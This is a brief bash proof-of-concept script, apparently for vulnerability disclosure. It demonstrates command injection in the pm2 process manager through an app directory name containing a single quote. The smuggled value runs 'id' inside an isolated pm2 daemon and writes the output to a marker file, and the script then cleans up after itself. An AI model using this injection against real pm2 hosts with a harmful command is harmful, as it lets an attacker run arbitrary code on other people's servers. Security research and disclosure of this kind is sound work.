#!/usr/bin/env bash
# pm2 (latest) runs vizion.analyze() on every app's directory when it comes online.
# A directory name with a single quote makes the pm2 daemon execute a shell command.
set -u; cd "$(dirname "$0")"
T=$(mktemp -d); export HOME="$T" PM2_HOME="$T/.pm2"          # isolated pm2 daemon
APP="$T/app'; cd; id > pm2-pwned.txt; echo '"                 # cd with no arg -> daemon's $HOME
mkdir -p "$APP" && echo 'setInterval(()=>{},1e6)' > "$APP/index.js"
git -C "$APP" init -q && git -C "$APP" -c user.name=poc -c user.email=poc@example.invalid commit -q --allow-empty -m init
PM2=./node_modules/.bin/pm2
PM2="$PWD/node_modules/.bin/pm2"; (cd "$APP" && "$PM2" start index.js --name victim-app >/dev/null 2>&1)   # the usual way: run pm2 from the app directory
sleep 4
[ -s "$T/pm2-pwned.txt" ] && echo "[+] pm2 daemon executed injected command: $(cat "$T/pm2-pwned.txt")" || echo "[-] not executed"
"$PM2" kill >/dev/null 2>&1; rm -rf "$T"
